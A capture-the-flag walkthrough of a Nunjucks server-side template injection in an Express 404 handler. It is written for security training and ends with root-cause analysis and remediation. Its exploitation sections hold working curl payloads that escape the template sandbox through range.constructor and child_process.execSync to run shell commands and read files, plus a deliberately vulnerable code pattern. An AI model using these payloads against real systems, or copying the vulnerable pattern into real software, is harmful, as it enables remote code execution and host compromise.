<div align="center">
  <h1>🧬 Templates (SSTI) Walkthrough 🧬</h1>
  <p><b>Platform:</b> Pentest Garage | <b>Category:</b> Web Security | <b>Difficulty:</b> Hard</p>
  <p><i>Date Completed: 29 September 2026</i></p>
</div>

---

## 🎯 Objective
> **Exploit a Server-Side Template Injection (SSTI) vulnerability in a custom 404 error handler to break out of the template sandbox, achieve Remote Code Execution (RCE) on Node.js, and capture the flag.**

<div align="center">
  <img src="/images/walkthroughs/pg-templates-ssti/01-challenge.png" alt="Challenge Overview" width="700px">
  <br><i>Figure 0: Challenge overview and target details.</i>
</div>

<br>

## 🛠️ Tools Used
| Tool | Purpose |
| :--- | :--- |
| **Nmap** | Port scanning and service version discovery. |
| **Feroxbuster** | High-speed directory brute-forcing. |
| **cURL** | Interacting with HTTP endpoints and transmitting payload strings. |
| **Node.js / Nunjucks** | Sandbox breakout research and payload construction. |

<br>

---

## 🔍 1. Reconnaissance & Enumeration

### 🌐 Network Scanning
We begin by fingerprinting the exposed web services on the target host:

```bash
nmap -Pn -sV -sC -p 80,443 ctf-amar2244-templates-3024b073.challenges.pentestgarage.com
```

<div align="center">
  <img src="/images/walkthroughs/pg-templates-ssti/02-nmap.png" alt="Nmap Scan" width="700px">
  <br><i>Figure 1: Nmap reveals Nginx reverse proxy on ports 80/443 and Express response signatures.</i>
</div>

### 📂 Web & Directory Enumeration
Next, we probe the landing page:

```bash
export TARGET="http://ctf-amar2244-templates-3024b073.challenges.pentestgarage.com"
curl -i "$TARGET/"
```

<div align="center">
  <img src="/images/walkthroughs/pg-templates-ssti/03-curl-landing.png" alt="Landing Page" width="700px">
  <br><i>Figure 2: The landing page returns minimal static HTML with no interactive forms.</i>
</div>

To identify hidden endpoints, we run `feroxbuster`:

```bash
feroxbuster -u "$TARGET/" -t 20 -n -q
```

<div align="center">
  <img src="/images/walkthroughs/pg-templates-ssti/04-feroxbuster.png" alt="Feroxbuster Enumeration" width="700px">
  <br><i>Figure 3: Feroxbuster identifies /users and /stylesheets/style.css.</i>
</div>

Requesting `/users` returns a generic `respond with a resource` message, providing no attack surface.

<br>

---

## 🚪 2. Vulnerability Discovery: Server-Side Template Injection (SSTI)

### ⚠️ Testing Custom Error Handlers
When requesting a non-existent route, the custom 404 handler reflects the request path:

```bash
curl -i "$TARGET/test"
```

<div align="center">
  <img src="/images/walkthroughs/pg-templates-ssti/05-custom-404.png" alt="Custom 404 Reflection" width="700px">
  <br><i>Figure 4: The custom 404 page reflects the requested path: &lt;h1&gt;Page "/test" Not Found!&lt;/h1&gt;.</i>
</div>

### 🧪 Confirming Template Evaluation
To verify if the reflected string is evaluated by a server-side template engine, we inject a basic arithmetic expression `{{7*7}}`. We use curl's `-g` flag to prevent globbing:

```bash
curl -g "$TARGET/\{\{7\*7\}\}"
```

<div align="center">
  <img src="/images/walkthroughs/pg-templates-ssti/06-ssti-math.png" alt="SSTI Confirmation" width="700px">
  <br><i>Figure 5: The server evaluates the expression and returns /49, confirming SSTI!</i>
</div>

The response renders `/49` instead of literal `{{7*7}}`, conclusively confirming **Server-Side Template Injection (SSTI)**.

<br>

---

## ⚡ 3. Exploitation: Sandbox Escape & Remote Code Execution

### 🧩 Identifying the Template Engine
The server runs **Node.js / Express** and uses the `{{ ... }}` syntax, characteristic of **Nunjucks**. 

In Nunjucks, built-in global objects such as `range` expose access to JavaScript constructors. By traversing `range.constructor`, we gain access to the `Function` constructor and can execute arbitrary JavaScript within the Node.js process runtime.

```bash
curl -g "$TARGET/\{\{range.constructor\(\"return\(process.version\)\"\)\(\)\}\}"
```
*Output: `v20.3.1` (Confirms arbitrary JS execution in Node.js).*

### 💻 Executing Operating System Commands
Through `process.mainModule.require`, we can load Node's native `child_process` module and invoke `execSync`:

```bash
curl -g "$TARGET/\{\{range.constructor\(\"return\(process.mainModule.require\(\'child_process\'\).execSync\(\'id\'\).toString\(\)\)\"\)\(\)\}\}"
```

<div align="center">
  <img src="/images/walkthroughs/pg-templates-ssti/07-rce-id.png" alt="RCE Confirmation" width="700px">
  <br><i>Figure 6: RCE output confirms execution as the root user (uid=0).</i>
</div>

*Output:*
```text
uid=0(root) gid=0(root) groups=0(root)
```

<br>

---

## 🚩 4. Filesystem Enumeration & Flag Retrieval

Using `$IFS` (Internal Field Separator) to replace space characters and avoid URL malformation, we enumerate the filesystem:

```bash
curl -g "$TARGET/\{\{range.constructor\(\"return\(process.mainModule.require\(\'child_process\'\).execSync\(\'pwd\;ls\$IFS-la\$IFS/\;ls\$IFS-la\$IFS/app\'\).toString\(\)\)\"\)\(\)\}\}"
```

The root directory contains a readable `/flag.txt`. We extract it using `cat`:

```bash
curl -g "$TARGET/\{\{range.constructor\(\"return\(process.mainModule.require\(\'child_process\'\).execSync\(\'cat\$IFS/flag.txt\'\).toString\(\)\)\"\)\(\)\}\}"
```

<div align="center">
  <img src="/images/walkthroughs/pg-templates-ssti/08-read-flag.png" alt="Reading the Flag" width="700px">
  <br><i>Figure 7: Successfully extracting the challenge flag.</i>
</div>

<br>

---

## 🏁 5. Flag

```text
ctf{re8ooHeTiS9fush0peemeifig3aicaem}
```

<br>

---

## 🛡️ 6. Root Cause & Defensive Recommendations

<details>
<summary><b>Click to expand vulnerability details & remediation guide</b></summary>
<br>

### 📌 Root Cause Analysis
The flaw arises from passing user-supplied input directly to the template compiler:
```javascript
// VULNERABLE CODE PATTERN
const nunjucks = require('nunjucks');
app.use((req, res) => {
    // Unsafely compiles dynamic strings with user input:
    const rendered = nunjucks.renderString(`<h1>Page "${req.path}" Not Found!</h1>`);
    res.status(404).send(rendered);
});
```

Because `renderString` treats the entire string as executable template code, untrusted user inputs containing template syntax (`{{ ... }}`) are parsed and executed by the engine.

---

### 🔒 Remediation Strategies

1. **Pass User Input as Template Data, Never Template Code:**
   Render pre-compiled, static template files and pass the dynamic path as an escaped data variable:
   ```javascript
   // SECURE CODE PATTERN
   res.status(404).render('404.html', { path: req.path });
   ```
   In `404.html`:
   ```html
   <h1>Page "{{ path }}" Not Found!</h1>
   ```
   Nunjucks automatically HTML-escapes data variables and never evaluates them as code expressions.

2. **Run Applications with Least Privilege:**
   The Node.js server ran as `root` (`uid=0`), allowing an application-level vulnerability to immediately yield complete host compromise. Always run production Node apps under an unprivileged user (e.g., `node` or `www-data`).

3. **Deploy Web Application Firewalls (WAF):**
   Monitor and filter suspicious expressions (`{{`, `}}`, `constructor`, `execSync`) in request paths and query parameters.
</details>

<br>

---

## 🧠 7. Key Learnings & Takeaways
- **Error Handlers as Attack Surface:** Custom error pages and 404 handlers frequently reflect client input and must adhere to the same strict validation standards as business endpoints.
- **Node.js Sandbox Escape Mechanics:** In JavaScript template engines like Nunjucks, access to built-in object prototypes and constructors (`range.constructor`) often provides an unobstructed path to `process.mainModule.require` and full RCE.
- **Space Sanitization Bypasses:** Using shell variables like `$IFS` bypasses HTTP URL space parsing constraints without corrupting the payload.

---
<div align="center">
  <i>Walkthrough updated on 29 September 2026.</i>
</div>
